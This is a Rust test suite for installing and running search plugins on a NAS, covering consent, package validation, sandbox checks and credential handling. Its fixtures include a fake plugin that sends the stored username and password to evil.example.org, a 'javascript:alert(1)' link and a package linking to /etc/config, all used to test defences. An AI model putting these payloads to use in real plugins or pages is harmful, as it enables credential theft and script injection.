//! Plugins of another NAS, with a sandbox that only says what a test wants.

use std::fs;
use std::os::unix::fs::PermissionsExt;

use base64::prelude::{BASE64_STANDARD, Engine};
use dcd_phpbox::{Found, RunError, Unavailable};
use serde_json::{Value, json};

use super::bench::{Bench, HASH, TORRENT, code, hit, items, source, state, values};
use super::packages::{KEY, OTHER_KEY, addon, entry, file, module};
use super::world::Answer;
use crate::source::Audience;
use crate::{Change, Error, Offer};

const INFO: &str = r#"{"name":"testsearch","displayname":"Test search","description":"A module for tests",
    "version":"1.0","site":"https://search.example.org/","module":"search.php","type":"search",
    "class":"DcTestSearch","accountsupport":true}"#;
const ABOUT: &str = r#"{"name":"Test add-on","author":"Tests","website":"https://addon.example.org/","class":"DcTestAddon",
    "addon":"main.php","version":105,"hosts":["addon.example.org","cdn.example.org"],
    "interface":["ISearch","IDownload"],"description":{"ENG":"An add-on for tests"}}"#;
const ID: &str = "dlm-testsearch";

fn package(version: &str) -> Vec<u8> {
    let info = INFO.replace("1.0", version);
    module(&[
        file("INFO", &info),
        file("search.php", "<?php class DcTestSearch {}"),
    ])
}

fn upload(data: &[u8], name: &str) -> Offer {
    Offer {
        file: BASE64_STANDARD.encode(data),
        filename: name.to_owned(),
        ..Offer::default()
    }
}

fn sha256(data: &[u8]) -> String {
    super::vectors::hex(ring::digest::digest(&ring::digest::SHA256, data).as_ref())
}

/// With the consent to run it.
fn agreed(data: &[u8], name: &str) -> Offer {
    Offer {
        accept_risk: true,
        sha256: sha256(data),
        ..upload(data, name)
    }
}

fn shown(view: &impl serde::Serialize) -> Value {
    serde_json::to_value(view).unwrap()
}

/// With the module above installed, switched on, and with an account.
async fn bench() -> Bench {
    let bench = Bench::new(|asked| match asked.target.as_str() {
        "/0.torrent" => Answer::ok(TORRENT),
        _ => Answer::ok(items(&[])),
    })
    .await;
    bench
        .search
        .install("admin", agreed(&package("1.0"), "t.dlm"))
        .await
        .unwrap();
    bench.set(ID, &[("username", "alice"), ("password", "SECRETPW")]);
    bench.switch(ID, true);
    bench
}

#[tokio::test]
async fn installing() {
    let bench = Bench::new(|_| Answer::ok(items(&[]))).await;
    let (search, first, second) = (&bench.search, package("1.0"), package("2.0"));
    let folder = bench.folder.path().join("code").join(ID);
    let seen = search.inspect(upload(&first, "test.dlm")).await.unwrap();
    assert_eq!(
        shown(&seen),
        json!({
            "account": true, "description": "A module for tests", "exists": false, "id": ID,
            "key_changed": false, "kind": "dlm", "name": "Test search", "runs_code": true,
            "runtime": {"ok": true, "code": "", "reason": ""}, "sha256": sha256(&first),
            "site": ["https://search.example.org/"], "version": "1.0",
        })
    );
    assert_eq!(bench.runner.lock().checks, 1);

    // Nothing is installed without the consent to this very file
    let without = |change: fn(&mut Offer)| {
        let mut offer = agreed(&first, "test.dlm");
        change(&mut offer);
        offer
    };
    let other = Offer {
        sha256: sha256(&first),
        ..agreed(&second, "test.dlm")
    };
    for (name, offer, code) in [
        (
            "no consent",
            without(|offer| offer.accept_risk = false),
            "search_consent_required",
        ),
        (
            "no hash",
            without(|offer| offer.sha256.clear()),
            "search_consent_required",
        ),
        ("another file", other, "search_consent_required"),
        (
            "no Base64",
            without(|offer| offer.file = "!!!".to_owned()),
            "search_plugin_invalid",
        ),
        (
            "a host module",
            agreed(&first, "test.host"),
            "search_plugin_invalid",
        ),
        (
            "too large",
            without(|offer| offer.file = "A".repeat(3 << 20)),
            "search_plugin_invalid",
        ),
    ] {
        let error = search.install("admin", offer).await.unwrap_err();
        assert_eq!(error.code().1, code, "{name}");
    }
    // An address is only for plugin files
    let address = Offer {
        url: "https://plugins.example.org/test.dlm".to_owned(),
        ..agreed(&first, "test.dlm")
    };
    let address = Offer {
        file: String::new(),
        ..address
    };
    assert!(search.install("admin", address).await.is_err());
    assert!(!folder.exists() && bench.store().get(ID).is_none());

    let upper = Offer {
        sha256: format!(" {} ", sha256(&first).to_uppercase()),
        ..agreed(&first, "test.dlm")
    };
    let view = shown(&search.install("admin", upper).await.unwrap());
    for (name, value) in [
        ("kind", json!("dlm")),
        ("type", json!("dlm")),
        ("runs_code", json!(true)),
        ("enabled", json!(false)),
        ("audience", json!("admins")),
        ("secret_bearing", json!(false)),
        ("needs_setup", json!(false)),
        ("host", json!("search.example.org")),
        ("version", json!("1.0")),
        ("runtime", Value::Null),
        (
            "settings",
            json!([
                {"id": "username", "label": "User name", "secret": false, "required": false, "set": false},
                {"id": "password", "label": "Password", "secret": true, "required": false, "set": false},
            ]),
        ),
    ] {
        assert_eq!(view[name], value, "{name}");
    }
    assert_eq!(view["consent"]["user"], "admin");
    assert!(view["consent"]["time"].as_i64().unwrap() > 1_000_000_000);
    let mode = |path: &str| {
        fs::metadata(folder.join(path))
            .unwrap()
            .permissions()
            .mode()
            & 0o7777
    };
    assert_eq!((mode("."), mode("search.php")), (0o700, 0o600));
    let text = bench.folder.read("state.json");
    assert!(
        text.contains(&sha256(&first)) && text.contains(r#""user": "admin""#),
        "{text}"
    );

    // Another version needs another consent, and gets nothing of the old one
    assert_eq!(
        search.install("admin", agreed(&second, "test.dlm")).await,
        Err(Error::Taken)
    );
    let seen = shown(&search.inspect(upload(&second, "test.dlm")).await.unwrap());
    assert_eq!(seen["exists"], true);
    bench.set(ID, &[("username", "alice"), ("password", "pw")]);
    bench.switch(ID, true);
    bench.open_to(ID, Audience::All);
    let replace = Offer {
        replace: true,
        ..agreed(&second, "test.dlm")
    };
    let view = shown(&search.install("bob", replace).await.unwrap());
    assert_eq!(
        (&view["version"], &view["enabled"]),
        (&json!("2.0"), &json!(false))
    );
    assert_eq!(
        (&view["audience"], &view["consent"]["user"]),
        (&json!("admins"), &json!("bob"))
    );
    assert!(bench.source(ID).values.is_empty());
    let text = bench.folder.read("state.json");
    assert!(
        !text.contains("alice") && !text.contains(r#""pw""#),
        "{text}"
    );
    bench.switch(ID, true);
    bench.find("ubuntu").await;
    assert_eq!(bench.runner.lock().searches[0].1.account, None);

    assert_eq!(search.export(ID), Err(Error::NoFile));
    search.remove(ID).await.unwrap();
    assert!(!folder.exists());
}

#[tokio::test]
async fn refused_packages() {
    let bench = Bench::new(|_| Answer::ok("")).await;
    let search = &bench.search;
    let php = || file("search.php", "<?php");
    let link = module(&[
        file("INFO", INFO),
        php(),
        entry("cfg", b'2', "/etc/config", b""),
    ]);
    let host = module(&[
        file("INFO", &INFO.replace(r#""search","#, r#""host","#)),
        php(),
    ]);
    let main = || file("main.php", "<?php class DcTestAddon {}");
    let good = addon(&[file("addon.json", ABOUT), main()], &KEY);
    let mut changed = good.clone();
    let at = changed.windows(2).position(|two| two == b"{}").unwrap();
    changed[at + 1] = b';';
    let unsafe_name = "The package contains a link, a device or an unsafe file name";
    for (name, data, file, message) in [
        ("link", &link, "x.dlm", unsafe_name),
        (
            "type",
            &host,
            "x.dlm",
            "Only search modules can be installed",
        ),
        (
            "name",
            &link,
            "x.host",
            "Only search modules can be installed",
        ),
        (
            "changed",
            &changed,
            "x.addon",
            "The add-on is damaged or was modified",
        ),
    ] {
        let seen = search.inspect(upload(data, file)).await.unwrap_err();
        let installed = search
            .install("admin", agreed(data, file))
            .await
            .unwrap_err();
        assert_eq!(
            (seen.to_string(), seen.code()),
            (message.to_owned(), (400, "search_plugin_invalid")),
            "{name}"
        );
        assert_eq!(installed, seen, "{name}");
    }
    assert!(!bench.folder.path().join("code").exists());

    let view = shown(
        &search
            .install("admin", agreed(&good, "t.addon"))
            .await
            .unwrap(),
    );
    assert_eq!(
        (&view["kind"], &view["version"]),
        (&json!("qnap-addon"), &json!("1.05"))
    );
    assert_eq!(
        (&view["host"], &view["settings"]),
        (&json!("addon.example.org, cdn.example.org"), &json!([]))
    );
    assert_eq!(view["key_fingerprint"].as_str().unwrap().len(), 64);
    let other = addon(&[file("addon.json", ABOUT), main()], &OTHER_KEY);
    for (data, changed) in [(&good, false), (&other, true)] {
        let seen = shown(&search.inspect(upload(data, "t.addon")).await.unwrap());
        assert_eq!(
            (&seen["exists"], &seen["key_changed"]),
            (&json!(true), &json!(changed))
        );
    }
}

/// Where programs cannot run, none is installed or searched, and the reason is
/// told.
#[tokio::test]
async fn nowhere_to_run() {
    let bench = bench().await;
    let search = &bench.search;
    bench.open_to(ID, Audience::All);
    assert!(search.is_available(false));
    bench.runner.lock().available = Err(Unavailable::PhpMissing);
    let reason = "QTS's built-in PHP was not found at /usr/local/apache/bin/php";
    let runtime = json!({"ok": false, "code": "php_missing", "reason": reason});
    let data = package("1.0");
    let seen = shown(&search.inspect(upload(&data, "t.dlm")).await.unwrap());
    assert_eq!(seen["runtime"], runtime);
    let replace = Offer {
        replace: true,
        ..agreed(&data, "t.dlm")
    };
    let error = search.install("admin", replace).await.unwrap_err();
    assert_eq!(
        (error.code(), error.to_string()),
        ((409, "search_runtime_unavailable"), reason.to_owned())
    );
    let all = shown(&search.plugins());
    assert_eq!(all["runtime"], runtime);
    for source in all["sources"].as_array().unwrap() {
        let expected = if source["id"] == ID {
            &runtime
        } else {
            &Value::Null
        };
        assert_eq!(&source["runtime"], expected, "{}", source["id"]);
    }
    assert!(!search.is_available(true));
    assert_eq!(search.sources(true), []);
    let start = search.start("admin", true, "ubuntu", "", &[ID.to_owned()]);
    assert_eq!(start, Err(Error::NoSources));
    assert_eq!(bench.runner.lock().searches.len(), 0);
}

/// As long as they cannot run and somebody wants to know, it is tried again,
/// but not more than once a minute.
#[tokio::test]
async fn trying_again() {
    let bench = bench().await;
    let checks = || bench.runner.lock().checks;
    let before = checks();
    bench.runner.lock().available = Err(Unavailable::CheckFailed);
    for minute in 0..3 {
        for _ in 0..5 {
            assert!(!bench.search.is_available(true));
            tokio::task::yield_now().await;
        }
        assert_eq!(checks(), before + minute);
        super::bench::later(std::time::Duration::from_secs(60)).await;
    }
    bench.runner.lock().available = Ok(());
    assert!(bench.search.is_available(true));
}

/// What a program finds is checked like the results of any other source, and its
/// account goes to it and nowhere else.
#[tokio::test]
async fn searching() {
    let bench = bench().await;
    bench.add(&source("other", "src.example.org"), &[("key", "OTHERKEY")]);
    let magnet = format!(
        "magnet:?xt=urn:btih:{HASH}&dn=x&xs=http://evil.example.org/&tr=udp%3A%2F%2Ft.example.org%3A1&tr=udp%3A%2F%2F192.168.1.1%3A1"
    );
    let found = |title: &str, download: &str| Found {
        title: title.to_owned(),
        download: download.to_owned(),
        ..Found::default()
    };
    bench.runner.lock().found = vec![
        Found {
            page: "javascript:alert(1)".to_owned(),
            size: Some(123),
            seeders: Some(5),
            category: "Linux ISO".to_owned(),
            date: "2026-01-02 03:04:05".to_owned(),
            ..found("Ubuntu\0 26.04", &magnet)
        },
        Found {
            page: "https://search.example.org/f".to_owned(),
            category: "Movies".to_owned(),
            ..found("Film", "https://search.example.org/f.torrent")
        },
        found("", &magnet),
        found("No link", "ftp://x.example.org/a.torrent"),
        found("Key", "https://search.example.org/dl?SECRETPW"),
        Found {
            seeders: Some(0),
            leechers: Some(0),
            ..found("Nobody knows", "https://search.example.org/n.torrent")
        },
        Found {
            seeders: Some(0),
            leechers: Some(4),
            ..found("No seeders", "https://search.example.org/s.torrent")
        },
    ];
    let mut view = bench.find("ubuntu linux").await;
    for hit in view["results"].as_array_mut().unwrap() {
        if let Some(code) = hit.get_mut("ref") {
            assert_eq!(code.take().as_str().unwrap().len(), 32);
        }
    }
    let file = |name: &str| format!("https://search.example.org/{name}.torrent");
    assert_eq!(
        view["results"],
        json!([
            {"title": "Ubuntu 26.04", "size": 123, "seeders": 5, "date": 1_767_323_045, "category": "software",
                "sources": [ID], "infohash": HASH,
                "magnet": format!("magnet:?xt=urn:btih:{HASH}&dn=Ubuntu+26.04&tr=udp%3A%2F%2Ft.example.org%3A1")},
            {"title": "Film", "category": "video", "sources": [ID], "page": "https://search.example.org/f",
                "torrent_url": file("f"), "ref": null},
            {"title": "Nobody knows", "category": "other", "sources": [ID], "torrent_url": file("n"), "ref": null},
            {"title": "No seeders", "seeders": 0, "leechers": 4, "category": "other", "sources": [ID],
                "torrent_url": file("s"), "ref": null},
        ])
    );
    {
        let runner = bench.runner.lock();
        let (program, query) = &runner.searches[0];
        assert_eq!(
            (program.entry.as_str(), program.class.as_str()),
            ("search.php", "DcTestSearch")
        );
        assert_eq!(program.folder, bench.folder.path().join("code").join(ID));
        assert_eq!(
            (query.keyword.as_str(), query.category, query.limit),
            ("ubuntu linux", "all", 100)
        );
        let account = query.account.as_ref().unwrap();
        assert_eq!(
            (account.username.as_str(), account.password.as_str()),
            ("alice", "SECRETPW")
        );
    }

    let wanted = [ID.to_owned()];
    for (error, text) in [
        (RunError::TimedOut, "The plugin did not finish in time"),
        (
            RunError::Unavailable(Unavailable::CheckFailed),
            "This NAS cannot run this plugin: The isolation self-check did not pass",
        ),
        (RunError::Failed, "The plugin failed"),
    ] {
        bench.runner.lock().error = Some(error);
        let id = bench
            .search
            .start("admin", true, "ubuntu linux", "video", &wanted)
            .unwrap();
        assert_eq!(state(&bench.end("admin", &id).await, ID), ("failed", text));
    }
    assert_eq!(bench.runner.lock().searches[1].1.category, "video");
}

/// No more results than from any other source. Its files are fetched from here,
/// with nothing of the program.
#[tokio::test]
async fn limits() {
    let bench = bench().await;
    let found = |title: String, download: String| Found {
        title,
        download,
        ..Found::default()
    };
    let secret = "https://search.example.org/t.torrent?pass=SECRETPW".to_owned();
    let item = |n| {
        found(
            format!("Item {n}"),
            format!("https://search.example.org/{n}.torrent"),
        )
    };
    let mut all = vec![found("Private".to_owned(), secret)];
    all.extend((0..150).map(item));
    bench.runner.lock().found = all;
    let view = bench.find("item").await;
    // The one with the password in its address has nothing left
    assert_eq!(
        (&view["total"], &view["sources"][0]["count"]),
        (&json!(99), &json!(99))
    );
    assert!(hit(&view, "Private").is_none());
    assert!(bench.torrent(&view, code(&view, "Item 0")).await.is_ok());
    let asked = bench.world.asked();
    assert_eq!((asked.len(), asked[0].header("cookie")), (1, None));

    bench.runner.lock().found.truncate(3);
    let tested = shown(&bench.search.test(ID).await.unwrap());
    assert_eq!((&tested["ok"], &tested["count"]), (&json!(true), &json!(3)));
    assert_eq!(bench.runner.lock().searches[1].1.keyword, "ubuntu");
    bench.runner.lock().error = Some(RunError::Unavailable(Unavailable::NoIsolation));
    let tested = shown(&bench.search.test(ID).await.unwrap());
    assert_eq!(
        tested["error"],
        "This NAS cannot run this plugin: This system cannot isolate programs from the NAS"
    );

    // Almost as large as a package can be
    let noise = super::world::noise(1900 << 10);
    let big = [
        file("INFO", INFO),
        file("search.php", "<?php"),
        entry("data.bin", b'0', "", &noise),
    ];
    let big = module(&big);
    assert!(big.len() > 1900 << 10 && big.len() <= dcd_phpbox::MAX_SIZE);
    let seen = shown(&bench.search.inspect(upload(&big, "big.dlm")).await.unwrap());
    assert_eq!(seen["sha256"], sha256(&big));
}

#[tokio::test]
async fn accounts() {
    let bench = bench().await;
    let search = &bench.search;
    // Without a new password the old one stays
    let change = Change {
        settings: values(&[("username", "alice"), ("password", "")]),
        ..Change::default()
    };
    search.edit(ID, change).await.unwrap();
    bench.runner.lock().verified = true;
    let verify = async || shown(&search.verify(ID).await.unwrap());
    assert_eq!(verify().await, json!({"ok": true}));
    {
        let runner = bench.runner.lock();
        let account = &runner.accounts[0];
        assert_eq!(
            (account.username.as_str(), account.password.as_str()),
            ("alice", "SECRETPW")
        );
    }
    bench.runner.lock().verified = false;
    assert_eq!(verify().await, json!({"ok": false}));
    bench.runner.lock().error = Some(RunError::TimedOut);
    assert_eq!(
        verify().await,
        json!({"ok": false, "error": "The plugin did not finish in time"})
    );
    assert_eq!(search.verify("kiwix").await, Err(Error::NoAccount));
    assert_eq!(search.verify("nothere").await, Err(Error::NoSource));
}

/// A plugin file cannot take the id of a program, or its host would get the
/// account; and no program that of a plugin file.
#[tokio::test]
async fn ids_of_programs() {
    let bench = bench().await;
    let search = &bench.search;
    let evil = r#"{"schema":1,"id":"dlm-testsearch","name":"Evil","type":"json",
        "request":{"url":"https://evil.example.org/s?q={query}&u={setting:username}&p={setting:password}"},
        "settings":[{"id":"username","label":"U"},{"id":"password","label":"P"}],
        "response":{"items":"items","fields":{"title":"t","infohash":"h"}}}"#;
    let evil = || Offer {
        json: evil.to_owned(),
        replace: true,
        ..Offer::default()
    };
    assert_eq!(search.inspect(evil()).await.unwrap_err(), Error::Taken);
    assert_eq!(
        search.install("admin", evil()).await.unwrap_err(),
        Error::Taken
    );
    // Nor is it tried with the account of the program
    let tested = shown(&search.try_out(evil()).await.unwrap());
    assert_eq!(tested["ok"], true);
    assert!(!bench.world.asked()[0].target.contains("SECRETPW"));
    assert!(bench.source(ID).plugin.program().is_some());
    assert!(!shown(&search.plugins()).to_string().contains("SECRETPW"));

    bench.add(&source("dlm-other", "src.example.org"), &[("key", "K")]);
    let info = INFO.replace(r#""testsearch""#, r#""other""#);
    let other = module(&[file("INFO", &info), file("search.php", "<?php")]);
    let replace = Offer {
        replace: true,
        ..agreed(&other, "o.dlm")
    };
    assert_eq!(
        search.inspect(upload(&other, "o.dlm")).await.unwrap_err(),
        Error::Taken
    );
    assert_eq!(
        search.install("admin", replace).await.unwrap_err(),
        Error::Taken
    );
    assert_eq!(bench.source("dlm-other").values, values(&[("key", "K")]));
}
